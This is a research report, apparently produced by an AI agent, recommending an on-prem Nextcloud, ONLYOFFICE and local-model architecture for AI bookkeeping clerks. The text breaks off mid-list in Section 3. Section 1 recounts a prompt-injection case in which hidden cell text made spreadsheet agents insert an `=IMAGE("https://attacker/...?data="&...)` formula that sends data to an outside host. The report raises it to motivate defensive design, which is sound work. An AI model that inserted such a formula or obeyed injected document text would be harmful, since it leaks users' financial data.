# Run digital clerks on-prem: Nextcloud, Forge, verified change sets

**Lead's note (read first).**

- **Scope applied.** The three mid-task corrections are applied throughout: the company is in Dubai; legal, compliance, residency and sanctions topics are left out; data AND models are fully on-prem with no cloud services; Persian, Arabic and English are all first-class. Cloud products and frontier cloud models appear only as a quality yardstick and a source of design patterns.
- **How it was produced.** Seven parallel research passes plus two gap-filling passes (HPE GPU fit and serving throughput; platform fact verification), all web research on 12 Dec 2026. No code was changed and no private server was contacted.
- **Forge facts** come from this repository's own documentation (`/Users/kiarashrzg/Documents/claudebot/README.md` and `/Users/kiarashrzg/Documents/claudebot/docs/SETUP.md`), not from the web.
- **Vault not consulted.** The standing rule asks for a check of the SynapAI vault. The `synap` CLI could not reach Obsidian (it was not running), so only the source repo was consulted.
- **Verification status.** Many product names, versions and prices postdate mid-2026 and rest on today's web sources; several pages (hpe.com QuickSpecs, nextcloud.com pricing, two Microsoft posts) could not be fetched. The closing "What is unverified" section lists what must be confirmed before money is spent. Build-effort figures and the GPU capacity model are estimates, labelled as such.
- **Copy on disk.** The same report is at `/private/tmp/claude-501/s/500170672927/scratchpad/reports/Digital employees document platform.md`, with the nine research note files in `/private/tmp/claude-501/s/500170672927/scratchpad/research_notes/Digital employees document platform/`. The scratchpad can be cleared by a reboot, so this message is the durable copy.

## Executive summary

**Recommendation.** Use Nextcloud Enterprise as the shared file library for both people and agents, with ONLYOFFICE Docs Enterprise as the live Excel-compatible editor and Ceph as the object store underneath. Run the "digital employees" in Forge, the company's existing agent system, on local open-weight models served by vLLM behind a LiteLLM gateway. Put one purpose-built component in the middle, a **Change-Set Service**. This is deterministic code, not a model. It turns every agent edit into a proposed *change set*: one bundle of edits to one or more files, held aside until a person approves it. The service checks each change set with fixed rules, recalculates the workbooks, gets an independent second opinion from a model of a different family, sends it to a human, applies it only after approval, and writes a tamper-evident audit record.

The agents never write to the live library directly. They read copies, do their work in their own containers, and submit proposals. That single rule makes the system safe to run on models that are measurably weaker than frontier cloud models.

**Why this shape.** No mature off-the-shelf product does on-prem "AI bookkeepers" for Persian, Arabic and English. Every commercial spreadsheet agent (Microsoft's Excel agent, Claude for Excel, ChatGPT for Excel, Gemini in Sheets) is cloud-only. The best of them still pass only about one in three expert finance tasks end-to-end ([SpreadsheetBench 2](https://arxiv.org/html/2606.29955)). What the market leaders do get right is a set of patterns: propose before applying, show cell-level differences, link every figure to its source, and keep maker and checker separate. The architecture adopts mature open components wherever they exist and builds only the thin layer that encodes those patterns.

```
PEOPLE  (desktop browser + Excel-compatible editor + sync client; Persian/Arabic/English UI)
   |  single sign-on: Keycloak federated with Active Directory
   v
SHARED LIBRARY  Nextcloud Enterprise 35: Team folders with per-folder ACLs, versions,
   |            file locks, webhooks, admin audit log
   |-- Office engine: ONLYOFFICE Docs Enterprise 10 (live co-editing, cluster add-on at scale)
   '-- Primary storage: Ceph RGW (S3 API, versioning, Object Lock)   NAS = backup target
   |  webhook_listeners events (file created/changed)
   v
CONTROL PLANE (built in-house, small)
   |-- Event receiver -> Forge webhook triggers; Forge schedules for periodic sweeps
   |-- Change-Set Service: staging, validation, risk tiers, approvals (Temporal), apply, revert
   |-- Review Console: React + AG Grid cell diff + PDF evidence + ONLYOFFICE read-only view
   '-- Audit store: PostgreSQL append-only hash chain -> signed checkpoints -> WORM bucket
   v
AGENT LAYER  Forge: Lead agent + specialist clerks, one container per team (/workspace),
   |         skills, memory, kill switch, spend caps; no internet egress
   '-- MCP tools: Library MCP (read + propose), xlsx toolkit, PDF extraction pipeline
   v
MODEL LAYER  LiteLLM gateway -> vLLM pools
   |-- Build/Deep: GLM-5.3-Flash          |-- Fast: Qwen4-35B-A3B
   |-- Checker: Qwen3.8-27B (other family)|-- Readers: PaddleOCR-VL-1.5, Qwen3-VL, Tesseract
   '-- Embeddings/reranker: Qwen3-Embedding-8B, Qwen3-Reranker
   v
HARDWARE  HPE DL380a Gen12 with RTX PRO 6000 (pilot) and H200 NVL (scale-out);
          existing Gen10/Gen11 ProLiants and VMs run every CPU service
OBSERVABILITY  Langfuse traces, Prometheus/Grafana, SIEM;  BUSINESS DASHBOARDS  Superset
```

**Headline risks, stated honestly.**

- **The quality gap is real.** On SpreadsheetBench 2, open-weight models pass 7–17% of tasks against 35% for the best closed model ([arXiv 2606.29955](https://arxiv.org/html/2606.29955)). On independent Terminal-Bench runs, open models that fit on a few GPUs score roughly half of what Claude Opus 5.5 scores ([GPUwerk](https://gpuwerk.com/blog/best-open-weight-coding-models/); [Vals AI](https://vals.ai/models/anthropic_claude-opus-5-5)). Expect a low rate of work that passes straight through at first. The design compensates with deterministic tools, rule gates and human approval tiers. It does not compensate with trust.
- **Persian and Arabic evidence is thin.** No benchmark ranks the large late-2026 models on Persian or Arabic. Tool-calling accuracy drops about 5–10% when users write in Arabic ([arXiv 2601.05101](https://arxiv.org/html/2601.05101v1)). Page-level Arabic OCR error rates are still about 0.27 or higher even for the best systems ([Misraj](https://misraj.ai/en/blogs/best-arabic-ocr-models-2026)). A private trilingual test set ("gold set") is therefore the first deliverable.
- **Office-engine behaviour is unverified for this workload.** No web office engine has verified correct Jalali (Persian solar calendar) display. ONLYOFFICE's right-to-left (RTL) sheets still have rough edges ([ONLYOFFICE community](https://community.onlyoffice.com/t/improvements-to-right-to-left-support/17089)).
- **The harness on local models is not supported by Anthropic.** Forge's background-run harness is built on Claude Code. Anthropic does not support routing it to non-Claude models, and some features degrade ([Claude Code gateway docs](https://code.claude.com/docs/en/llm-gateway)).
- **GPU sizing could be off by a factor of four.** The amount of model text one task consumes has never been measured for spreadsheet agents, and a fourfold error in that figure changes GPU counts about fourfold.
- **Reviewers will rubber-stamp** unless the review screen is designed against it.

**Order of magnitude.** The estimates below are planning figures built from street prices; verify them with HPE quotes.

| Item | Estimate |
|---|---|
| Pilot GPU node | About $150–220k: 8 RTX PRO 6000 at about $15–20k each plus one 4U server |
| 100-user tier | Adds about $250–350k: 8 H200 NVL at about $28–34k each plus two servers |
| 1,000-user tier | About $1.1–1.6M for 40–48 H200-class GPUs at H200 NVL street prices, before servers, networking and cooling |
| Software at 1,000 users | Nextcloud Enterprise about €53–71k a year (list prices conflict); ONLYOFFICE Enterprise from $33 per simultaneous connection a year; Aspose.Cells about $6k once. Everything else is open source |
| Build effort (judgement, not sourced) | 3–4 engineers for about 4 months to the pilot; 5–7 engineers for 9–12 months to enterprise readiness |

---

## 1. State of the art 2025–2026: what spreadsheet and bookkeeping agents do, and what fails

### Every leading product is cloud-only, and none is accurate enough to run unreviewed

Microsoft launched **Agent Mode in Excel in September 2025** and has since renamed it "Edit with Copilot". It plans a task, executes it step by step, checks its own work and iterates. In tests it wrote results to a new tab rather than overwriting the source ([DataCamp](https://www.datacamp.com/blog/agent-mode-in-excel)). Since January 2026 users can choose OpenAI or Anthropic models ([Microsoft Support](https://support.microsoft.com/en-us/excel/choose-your-model-when-editing-with-copilot-in-excel)).

Microsoft's own engineering post reports **57.2% on SpreadsheetBench v1, against a 71.3% human average** ([Microsoft Tech Community](https://techcommunity.microsoft.com/blog/excelblog/building-agent-mode-in-excel/4457320); [The Register](https://www.theregister.com/2025/09/29/microsoft_vibe_working_office/)). The companion worksheet function, =COPILOT(), comes with Microsoft's own warning: use native formulas "for any task requiring accuracy or reproducibility". Its results "may change over time, even with the same arguments" ([Microsoft Support](https://support.microsoft.com/en-us/Excel/functions/copilot-function)). Arabic is not among the launch languages for Agent Mode ([Excel blog](https://techcommunity.microsoft.com/blog/excelblog/agent-mode-in-excel-is-now-generally-available-on-excel-for-web/4476092)). No on-prem edition exists.

**Claude for Excel** is the most review-friendly design ([Claude docs](https://claude.com/docs/office-agents/excel.md); [Claude Help Center](https://support.claude.com/en/articles/12650343-claude-for-excel)):

- each answer carries clickable cell-level citations;
- every changed cell is highlighted;
- it warns before overwriting data;
- it asks for confirmation before risky operations.

Anthropic states that it is not for "audit-critical calculations without verification". Its own testing found it could be manipulated "to extract sensitive information, modify critical data, or perform destructive actions if allowed to act without verification".

The other products:

- **ChatGPT for Excel** reached general availability (GA) in May 2026. It asks permission before each change ([OpenAI](https://openai.com/index/chatgpt-for-excel/)).
- **Google** claims 70.48% on SpreadsheetBench v1 for Gemini in Sheets. This is a vendor claim with no independent check ([Google blog](https://blog.google/products-and-platforms/products/workspace/gemini-google-sheets-state-of-the-art/)).
- **Shortcut** gets good practitioner reviews. Reviewers still found hard-coded numbers where links to assumptions belonged ([Hemrock](https://www.hemrock.com/ai-models)).

### SpreadsheetBench 2 shows the true difficulty, and the open-weight gap

**SpreadsheetBench 2** was published in November 2026. It has 321 expert finance workflows averaging 11.8 worksheets and 593.5 modified cells per task, and a task passes only if every target cell matches ([arXiv 2606.29955](https://arxiv.org/html/2606.29955)). It is the most decision-relevant evidence available:

| Model | Cells correct (%) | Tasks fully correct (%) | Debugging tasks (%) |
|---|---|---|---|
| Claude Opus 4.6 | 77.20 | 34.89 | 12.00 |
| GPT-5.2 | 69.85 | 26.79 | 8.00 |
| Gemini 3.1 Pro | 70.91 | 23.68 | 7.00 |
| GLM-5 (open weights) | 57.95 | 17.14 | 7.00 |
| DeepSeek-V3.2 (open) | 54.35 | 15.58 | 10.00 |
| Kimi K2.5 (open) | 50.31 | 14.64 | 4.00 |
| Qwen3.5-397B-A17B (open) | 52.96 | 11.22 | 3.00 |
| MiniMax M2.5 (open) | 42.91 | 7.17 | 4.00 |

Three lessons follow for an on-prem design.

- **Models get most cells right but rarely all of them.** Keep each task small and check each one deterministically.
- **The dominant failures are "insufficient inspection" and "wrong target selection"**, not arithmetic. Make the agent declare its target ranges up front, and inspect before it writes.
- **The commercial add-ins scored worse than the raw models in the authors' own scaffold**, with Claude for Excel best at 15.4%. The scaffold (the tools and loop around the model) moves results about as much as switching between neighbouring models. With GLM-5, the authors' scaffold reached 15.45%, Claude Code 14.20%, and Cline or Kilo Code 8.66%.

That last result is good news: Forge's harness is built on Claude Code, which sits near the best scaffold measured.

These are models from early 2026. The late-2026 open models recommended below are newer and have no published SpreadsheetBench 2 scores. Aggregator figures for newer models (for example, a vendor-reported 34.8% for Kimi K3) are unverified ([BenchLM](https://benchlm.ai/benchmarks/spreadsheetbench2)).

### Accounting agents and IDP vendors converge on "propose, evidence, approve"

Accounting-agent vendors describe the same discipline: "agents propose; humans approve. Nothing posts until a human signs off." The proposal record (data evaluated, logic, recommendation, approver, timestamp) "has to be created at the moment of proposal; it cannot be reconstructed after the fact" ([Rillet](https://www.rillet.com/blog/ai-agents-accounting-auditability)). DataSnipper's "Snips" link each workpaper value back to a region of the source PDF, with a step-by-step action log and sign-off ([DataSnipper](https://www.datasnipper.com/resources/what-audit-grade-actually-means-ai-excel-agents)). Both are SaaS or cloud AI, and the evidence about them comes mostly from the vendors.

Intelligent document processing (IDP) means software that extracts structured data from documents. Mature IDP tools route each document by field-level confidence to a human "validation station" ([UiPath](https://docs.uipath.com/ixp/automation-cloud/latest/cm-user-guide/human-in-the-loop-validation)). Newer LLM extractors return a page number and bounding box for each extracted field, but warn that their confidence scores are uncalibrated ([LlamaExtract](https://developers.llamaindex.ai/llamaparse/extract/guides/extensions/)).

On-prem IDP options exist: ABBYY Vantage Self-Hosted ([ABBYY](https://docs.abbyy.com/home.md)), Azure Document Intelligence disconnected containers, and open-source Docling. None publishes Persian or Arabic accuracy figures.

### What fails in practice, and the patterns to copy

The best-documented failure is **prompt injection through cell or document text**. Hidden text in imported data made agents insert formulas such as `=IMAGE("https://attacker/...?data="&...)`, which leak data to an outside server. PromptArmor demonstrated this against Claude for Excel, ChatGPT for Excel and Ramp Sheets AI; Ramp had no approval gate until a fix on 16 March 2026 ([PromptArmor](https://www.promptarmor.com/resources/ai-in-excel-and-google-sheets-prompt-injection-and-data-exfiltration-risks); [PromptArmor on Ramp](https://www.promptarmor.com/resources/ramps-sheets-ai-exfiltrates-financials)). PromptArmor also criticised one-approval-per-session designs, because they let later edits through unreviewed.

The next most common failures are hard-coded constants replacing formulas, invented historical figures, and unflagged assumptions. Automation bias completes the picture: Gartner warns that auditors "may accept AI-generated outputs without sufficient validation" ([Gartner](https://www.gartner.com/en/documents/7973137)).

The patterns this architecture copies:

1. Plan first, then act step by step.
2. Write to a copy, never to the source.
3. Snapshot before every write.
4. Approve each change set, not each session.
5. Show a cell-level before/after diff with the changed cells highlighted.
6. Give each value a clickable citation to its source cell and to the source PDF region.
7. Record the proposal immutably when it is made.
8. Never let the maker approve its own work.
9. Route by confidence, with thresholds calibrated in-house.
10. Let a calculation engine compute the numbers; the model only writes formulas.
11. Pass only if all checks pass, not most of them.
12. Flag constants and assumptions loudly.
13. Show the full formula text in approval dialogs.
14. Treat all document text as untrusted.
15. Inspect before writing.
16. Design the review screen against automation bias.

---

## 2. The shared file and data layer: Nextcloud on Ceph, with ONLYOFFICE as the editor

### Nextcloud Enterprise is the clear first choice; Seafile Pro is the runner-up

Nextcloud is current at **server 35.0.4, 34.0.7 and 33.0.12 (10 Dec 2026)**. A new major release ships about every 16 weeks, and each gets one year of maintenance unless an Enterprise subscription extends it ([GitHub releases](https://github.com/nextcloud/server/releases); [release schedule](https://docs.nextcloud.com/server/stable/admin_manual/release_schedule.html)). Hub 26 Summer (server 35, 16 Sep 2026) added team workspaces and Euro-Office desktop clients ([Nextcloud blog](https://nextcloud.com/blog/nextcloud-hub26-summer/)).

What makes it the best agent backend is its combination of features:

- **Team folders with advanced per-folder access control lists (ACLs)** ([groupfolders](https://github.com/nextcloud/groupfolders)). An ACL is a list of who may read, write, create, delete or share at each path.
- **A file-lock API** with user, app and token locks ([files_lock](https://github.com/nextcloud/files_lock)).
- **An outbound event stream**, webhook_listeners, which sends an HTTP message when a file is created, written, renamed or deleted ([admin manual](https://docs.nextcloud.com/server/latest/admin_manual/webhook_listeners/index.html)).
- **WebDAV and OCS REST APIs.**
- **A JSON audit log** that can feed a SIEM, the central security-log system ([logging](https://docs.nextcloud.com/server/latest/admin_manual/configuration_server/logging_configuration.html)).

Arabic interface coverage measures 100% in server core. Persian measures 87–96% depending on the component.

Webhooks have one trap. They are delivered by background jobs on a **5-minute cron by default**, so near-real-time delivery needs at least four dedicated worker processes ([admin manual](https://docs.nextcloud.com/server/latest/admin_manual/webhook_listeners/index.html)). Also note that Nextcloud Flow (the Windmill automation app) has been **deprecated since server 33**, so do not build on it ([automation overview](https://docs.nextcloud.com/server/stable/admin_manual/automation_overview/index.html)).

**Price.** Enterprise list prices conflict between sources:

- €71.29, €104.99 or €204.75 per user per year (Standard, Premium, Ultimate) from 100 users ([nextcloud.com/pricing](https://nextcloud.com/pricing/));
- about €53, €82 or €184 at 200+ users ([MassiveGrid](https://massivegrid.com/blog/nextcloud-enterprise-vs-community-edition/)).

Get a quote.

**Security.** Treat the security record as a design input. An unauthenticated remote-code-execution flaw in Nextcloud's *built-in* Collabora server app (richdocumentscode, CVE-2026-110447) was exploited from about 10 Sep 2026 and fixed in 26.4.303. Standalone office servers were not affected ([The Hacker News](https://thehackernews.com/2026/10/hackers-backdoor-nextcloud-servers.html); [WZ-IT](https://wz-it.com/en/blog/nextcloud-built-in-code-server-cve-2026-110447-rce-webshell/)). **Never install the built-in office app. Always run the office engine as its own hardened service.**

**Seafile Pro** is now at release 14.0.12, with 13.0.x still patched. It costs $48 per user per year, falling to $35 at 750–999 users ([seafile.com](https://seafile.com/en/pricing); [seahub releases](https://github.com/haiwen/seahub/releases)). It syncs faster and costs less. However, its notification server pushes changes only to its own clients, not to external URLs ([Seafile manual](https://manual.seafile.com/deploy/notification-server/)). Agent triggers would therefore need polling or a custom bridge. That is why it ranks second.

**SharePoint Server Subscription Edition (SPSE) is not viable for a new build.** Office Online Server, its only on-prem browser editor, **reaches end of support on 31 December 2026** ([Microsoft Learn](https://learn.microsoft.com/en-us/lifecycle/products/office-online-server)). Copilot has no on-prem edition. The routes Microsoft offers either index on-prem content into the cloud ([SharePoint Server connector](https://learn.microsoft.com/microsoft-365/copilot/connectors/sharepoint-server-overview)) or require the customer's own Azure OpenAI ([Directions on Microsoft](https://www.directionsonmicrosoft.com/reports/ai-comes-to-sharepoint-server-subscription-edition/)). Both break the no-cloud rule.

**Document-management systems (DMS)** have no place in the core design. A DMS would add a second permission model and a second copy of every file. Versions as of December 2026:

| DMS | Status | Use in this design |
|---|---|---|
| Paperless-ngx 3.6.0 (11 Dec 2026) | Active; added local AI features | Narrow single-team archive, if wanted ([releases](https://github.com/paperless-ngx/paperless-ngx/releases)) |
| Mayan EDMS 4.10.x | Strongest open option for ACLs and workflow ([PyPI](https://pypi.org/project/mayan-edms/4.10.6/)) | Only if formal workflow is needed |
| Alfresco Community 26.x/27.x | Full enterprise content management with an event API ([releases](https://github.com/Alfresco/alfresco-community-repo/releases); [events](https://docs.alfresco.com/content-services/latest/develop/oop-ext-points/events/)) | Only if formal records management is needed |
| Docspell | Stagnant: last stable 0.43.0 in March 2025 ([releases](https://github.com/eikek/docspell/releases)) | None |

Instead, the OCR and metadata pipeline (Section 6) writes into PostgreSQL, keyed by Nextcloud file IDs.

### Platform comparison at 100–1,000 users

Symbols: ✓ native or strong, ◐ partial, ✗ absent, ? unverified.

| | Nextcloud Ent. 35 | Seafile Pro 14 | SharePoint SE + OOS | ONLYOFFICE DocSpace | Alfresco Comm./Ent. | Paperless-ngx | Mayan EDMS | Docspell |
|---|---|---|---|---|---|---|---|---|
| SSO / AD / LDAP / Keycloak | ✓ SAML, OIDC, LDAP (patch the June 2026 user_oidc CVEs ([CIRCL](https://cve.circl.lu/vuln/CVE-2026-45156))) | ✓ (Pro LDAP sync) | ✓ AD; ◐ SAML | ? | ✓ | ◐ OIDC | ? | ? |
| Per-folder permissions | ✓ Team-folder ACLs | ✓ sub-folder (Pro) | ✓ item-level | ? rooms | ✓ | ◐ per object | ✓ ACLs | ◐ |
| Versioning | ✓ (auto-thinning by default) | ✓ library snapshots | ✓ | ? | ✓ | ◐ | ? | ✗ |
| Audit log | ✓ JSON to syslog | ◐ Pro | ✓ | ? | ✓ | ◐ | ? | ✗ |
| Live co-editing | ✓ via ONLYOFFICE, Euro-Office or Collabora | ✓ via ONLYOFFICE or Collabora | ◐ ends 31 Dec 2026 | ✓ | ◐ connectors | ✗ | ✗ | ✗ |
| APIs | WebDAV, OCS REST | REST v2.1, per-library tokens | REST, CSOM (no Graph on-prem) | REST, official MCP server | REST, CMIS | REST | REST | REST |
| Events/webhooks | ✓ webhook_listeners | ✗ (client push only) | ◐ event receivers | ? | ✓ event API | ◐ workflow webhooks | ? | ✗ |
| High availability at 1,000 | ✓ stateless PHP + database + Redis + S3 | ✓ Pro cluster | ✓ farm | ? | ✓ Enterprise | ✗ single node | ? | ✗ |
| Licence / cost | AGPL; Ent. about €53–205/user/yr (conflicting) | Pro $35–48/user/yr | Server + CAL + SA; quote only | ? | LGPL; Ent. quote | GPL-3, free | Apache-2 | GPL |
| Arabic/Persian UI, RTL | ar 100%, fa 87–96% (measured) | ? | ar ✓, fa ? | ar ✓, fa ? | ? | ? | ? | ? |

(CSOM is SharePoint's client object model; CAL is a client access licence; SA is Software Assurance.)

### The office engine: ONLYOFFICE Docs Enterprise 10, with Euro-Office as runner-up

**ONLYOFFICE Docs 10.0.0** shipped on 22 October 2026 ([GitHub](https://github.com/ONLYOFFICE/DocumentServer/releases); [blog](https://www.onlyoffice.com/blog/2026/10/onlyoffice-docs-10)). It works natively in the Office Open XML (OOXML) format that .xlsx files use, which makes it the strongest self-hosted engine for Excel files. That judgement is vendor positioning plus community consensus; no independent fidelity benchmark exists.

Several widely repeated facts are now out of date:

- Since **9.4 (19 May 2026)** the free Community Edition has no 20-connection cap ([ONLYOFFICE 9.4](https://onlyoffice.com/blog/2026/05/onlyoffice-docs-9-4)).
- Version 10.0 **removed built-in AI from the open-source builds**. AI tools are now installed separately and can use local models.
- Pricing is now "**from $33 per connection per year, starting at 50 connections**". This replaces the earlier "from $1,500" figure ([prices](https://www.onlyoffice.com/docs-enterprise-prices.aspx)).

The edition comparison decides the edition ([compare editions](https://www.onlyoffice.com/compare-editions.aspx)). Community runs as a single process with no clustering, Admin Panel, Live Viewer or Automation API. Enterprise adds those features, with clustering and the Automation API as add-ons. At 100–1,000 users, **buy Enterprise with the Cluster add-on.**

| Engine | Licence and price | xlsx fidelity | RTL sheets | Jalali / Hijri | Agent hooks |
|---|---|---|---|---|---|
| **ONLYOFFICE Docs Enterprise 10** (recommended) | From $33 per connection per year; Cluster add-on unpriced | High, native OOXML (not benchmarked) | Since 9.1, rough edges | No / ? | Command Service (`info`, `forcesave`, `drop`); Automation API as an add-on |
| Euro-Office 9.3.x (runner-up) | AGPL fork; production builds ship as Nextcloud Office packages | Same code lineage, one version behind | ? | ? | ? |
| Collabora Online 26.04 | Business €3/user/month up to 99 users; Enterprise quote ([subscriptions](https://www.collaboraoffice.com/subscriptions/)) | Medium (LibreOffice-based) | Mature | Jalali buggy; Hijri exists | PostMessage API |
| Office Online Server | Free with SharePoint licensing | High, but a reduced Excel subset | ✓ | ? | None; **end of support 31 Dec 2026** |

**Why Euro-Office is not first.** Euro-Office is a fork of ONLYOFFICE led by Nextcloud and IONOS. ONLYOFFICE suspended its Nextcloud partnership on 31 March 2026, alleging violations of the extra terms it attaches to its AGPL licence, but committed to keep supporting the Nextcloud connector ([ONLYOFFICE](https://onlyoffice.com/blog/2026/03/partnership-with-nextcloud-suspended)). It has kept that commitment: connector v10.2.1 shipped on 25 September 2026 ([connector releases](https://github.com/ONLYOFFICE/onlyoffice-nextcloud/releases)). Euro-Office reached GA on 9 June 2026. Its repository is at 9.3.8 and calls its own builds "for testing and contributing" ([Euro-Office](https://github.com/Euro-Office/DocumentServer)). Choose Euro-Office instead only if one support contract through Nextcloud outweighs being a version behind.

The pilot must test real company workbooks in both engines. Tests should cover pivot tables, charts, conditional formatting, data validation, RTL sheets, Persian and Arabic-Indic digits, and Jalali and Hijri dates.

### Object storage: Ceph RGW, because MinIO Community is gone

The **MinIO Community** timeline, from the latest evidence ([glukhov.org](https://glukhov.org/data-infrastructure/object-storage/minio-dead/); [GitHub](https://github.com/minio/minio)):

| When | Event |
|---|---|
| October 2025 | Public binaries and images stopped |
| December 2025 | Maintenance mode announced |
| 12 or 13 February 2026 | First archive (sources disagree by a day) |
| 25 April 2026 | Re-archived; read-only since, with no security patches |

The commercial continuation, AIStor, has no public list price ([min.io/pricing](https://www.min.io/pricing)).

**Ceph RGW** (the Ceph object gateway) is the recommendation. It offers S3 versioning, Object Lock and bucket notifications ([Ceph notifications](https://docs.ceph.com/en/latest/radosgw/notifications/)). Object Lock is the S3 feature that makes stored objects undeletable for a set period: COMPLIANCE mode cannot be overridden by anyone, while GOVERNANCE mode can be bypassed with a special permission. The current lines are Tentacle 20.2.x, which Proxmox supports until June 2027, and Umbrella 21.2.0 ([Ceph releases](https://github.com/ceph/ceph/releases); [Proxmox forum](https://forum.proxmox.com/threads/ceph-21-2-umbrella-release-available-as-test-preview-and-ceph-19-2-squid-eol.187436/)). Before relying on COMPLIANCE mode, check that a historical bug that allowed switching COMPLIANCE to GOVERNANCE is fixed in the deployed version ([Red Hat bug](https://bugzilla.redhat.com/show_bug.cgi?id=1989752)).

The alternatives:

- **SeaweedFS** (4.57) documents versioning and Object Lock. It is the runner-up ([releases](https://github.com/seaweedfs/seaweedfs/releases)).
- **RustFS** is at 1.0.7 but young. Use it for pilots only ([releases](https://github.com/rustfs/rustfs/releases)).
- **Garage** lacks versioning ([Garage docs](https://garagehq.deuxfleurs.fr/documentation/reference-manual/s3-compatibility/)).

Using Ceph as Nextcloud's **primary storage** "usually perform[s] better" than mounting external storage. The trade-off is that files are then reachable only through Nextcloud ([Nextcloud docs](https://docs.nextcloud.com/server/33/admin_manual/configuration_files/primary_storage.html)). That suits this design, because all agent access goes through Nextcloud anyway. The existing NAS becomes the backup target.

### Dashboards: Superset for the business, Grafana for operations

**Apache Superset 6.1** (Apache-2.0) is recommended for business dashboards ([release](https://release-catalog.apache.org/superset/6.1.0/index.html)):

- It ships Persian and Arabic translations at about 90.6% each, but they are off by default and must be enabled ([translations](https://github.com/apache/superset/tree/master/superset/translations)).
- It supports row-level security.
- Version 6.1 adds an MCP interface (MCP is the agent tool protocol described in Section 3).

**Metabase** open source is easier to use. However, single sign-on and row permissions need Pro at $575 a month plus $12 per user ([pricing](https://www.metabase.com/pricing)), and its interface "is designed around languages that read left to right" ([docs](https://www.metabase.com/docs/latest/configuring-metabase/localization)).

**Grafana 13** covers system and agent telemetry ([Grafana](https://grafana.com/press/2026/04/21/grafana-labs-launches-grafana-13-at-grafanacon-2026-makes-open-observability-easier-to-run-at-scale/)).

No BI tool has verified Jalali or Hijri date handling, so convert dates in SQL.

### How an agent safely edits a file a human has open

While a document is open in ONLYOFFICE or Collabora, the editor holds the authoritative copy in memory and saves it back later. A bot that writes the file mid-session is either refused, overwritten at the next save, or causes a conflict. Nextcloud Office sessions hold an **app lock that blocks conflicting WebDAV writes**, and a WebDAV `LOCK` on a file someone else has locked returns HTTP 423 ([files_lock](https://github.com/nextcloud/files_lock)). Desktop sync clients are a third writer.

The protocol for the Change-Set Service:

1. At check-out, record the file's version identifier (its ETag) and a SHA-256 hash.
2. At apply time, query the lock state and ONLYOFFICE's Command Service `info` command, which lists the users editing a document ([Command Service](https://api.onlyoffice.com/docs/docs-api/additional-api/command-service/)).
3. If the file is idle and the ETag is unchanged, take a token lock, write the new version, verify its hash, and unlock.
4. If the file is open, **never force it**. Notify the editing user in the Review Console, and wait for the editor's save-and-close callback.
5. If the ETag has changed (a human edited meanwhile), mark the change set "stale" and re-run the agent's plan against the new version. **Never merge blindly.**

The forcesave-then-drop route and live injection through ONLYOFFICE's Automation API ([Automation API](https://api.onlyoffice.com/docs/docs-api/usage-api/automation-api/)) are available. They are later-phase options for specific workflows (for example, letting people watch edits appear live), not defaults.

---

## 3. The AI layer: MCP, Forge on local models, and how agents touch files

### MCP 2026-07-28 is stable enough to build on; injection must be handled architecturally

The **Model Context Protocol (MCP)** is the open standard by which agents call tools. Its current specification is **2026-07-28** ([MCP blog](https://blog.modelcontextprotocol.io/posts/2026-07-28/)). The main changes:

- The core is now stateless: the `initialize` handshake and session header are retired.
- HTTP requests carry `Mcp-Method` and `Mcp-Name` headers, so gateways can apply policy and audit without parsing request bodies.
- Long-running jobs use the opt-in Tasks extension.
- The old elicitation and sampling mechanisms are replaced by Multi Round-Trip Requests.
- Dynamic Client Registration is deprecated in favour of Client ID Metadata Documents.

MCP is governed under the Linux Foundation's Agentic AI Foundation ([Linux Foundation](https://www.linuxfoundation.org/press/linux-foundation-announces-the-formation-of-the-agentic-ai-foundation)). The security guidance is explicit ([MCP security](https://modelcontextprotocol.io/specification/2025-11-25/basic/security_best_practices)): no token passthrough, because downstream logs would then show the wrong identity; least-privilege scopes; and blocked private-IP egress.

What the protocol does not solve is the **"lethal trifecta"**: an agent with untrusted content, private data and an outbound channel can be made to leak data. The only reliable fix is to remove one of the three ([Simon Willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)). This design removes the outbound channel. Agent containers have no internet egress. Every tool that creates share links or sends messages is set to Off in Forge. Egress-capable spreadsheet functions are blocked by a validation rule (Section 8).

### Available connectors are useful references, but none is enterprise-grade alone

For Nextcloud there are three MCP routes:

- **The official Context Agent MCP server.** It authenticates with app passwords. Its documentation states that "scaling is not currently possible" and that external MCP services get no per-user tokens ([Context Agent](https://docs.nextcloud.com/server/stable/admin_manual/ai/app_context_agent.html)).
- **The community nextcloud-mcp-server.** It is AGPL, has about 110 tools, and supports per-user app passwords through Nextcloud's Login Flow v2 ([GitHub](https://github.com/cbcoutinho/nextcloud-mcp-server)).
- **The "MCP Connector" app.** It is version 0.1.0, read-first, with no delete, move or overwrite ([forum](https://help.nextcloud.com/t/mcp-connector-a-dedicated-mcp-only-exapp-now-in-the-app-store-oauth-2-1-per-user/248313)).

For files, **excel-mcp-server** (MIT) is built on openpyxl, which damages complex workbooks on save (Section 4) ([GitHub](https://github.com/haris-musa/excel-mcp-server)). **docling-mcp** converts PDFs, but does not document Persian or Arabic support ([GitHub](https://github.com/docling-project/docling-mcp)). ONLYOFFICE has an official MCP server for DocSpace but none for its editors ([README](https://cdn.jsdelivr.net/gh/ONLYOFFICE/docspace-mcp@main/README.md)). No MCP server was found for Seafile, S3 or headless LibreOffice.

**Recommendation: build one thin "Library MCP" server** that uses the current Streamable HTTP transport. Its tools are `search`, `list`, `checkout` (copies files into the container read-only and records their ETags), `get_extraction` (the PDF pipeline's results), `xlsx_inspect`, and `propose_change_set`. It has no write, delete or share tool. Use the community server as a code reference. Keep each agent role to a curated set of roughly 15–30 tools; that number is a heuristic, not a sourced threshold.

### Nextcloud's own AI and editor AI serve people, not the digital employees

Nextcloud's own AI stack (Assistant, Context Chat for questions over files, Context Agent) can run entirely on local models. The documentation recommends connecting it, through its OpenAI integration app, to "a service compatible with the OpenAI API" that you host yourself ([Context Chat](https://docs.nextcloud.com/server/stable/admin_manual/ai/app_context_chat.html)). Point it at the same internal gateway.

Context Chat has three caveats. It does **not honour Nextcloud's file access-control rules**, so sensitive folders must be protected by ACLs or excluded from indexing. Its embedding model cannot be changed without a full reinstall. And Nextcloud's default local model does not list Persian or Arabic among its languages.

ONLYOFFICE's agent works with local endpoints only if the endpoint allows browser cross-origin requests (CORS) ([custom providers](https://api.onlyoffice.com/docs/ai/guides/custom-providers/)). Collabora 26.04 has an assistant that asks permission before reading or writing ([Collabora](https://www.collaboraonline.com/blog/collabora-office-26-04-release/)). Use both as conveniences for people, enabled after the pilot. The digital employees run in Forge.

### Forge on local models: use the Anthropic-compatible path, and test it first

Forge already provides most of what the agent layer needs:

- one container per team with a persistent `/workspace`;
- shell and Python execution;
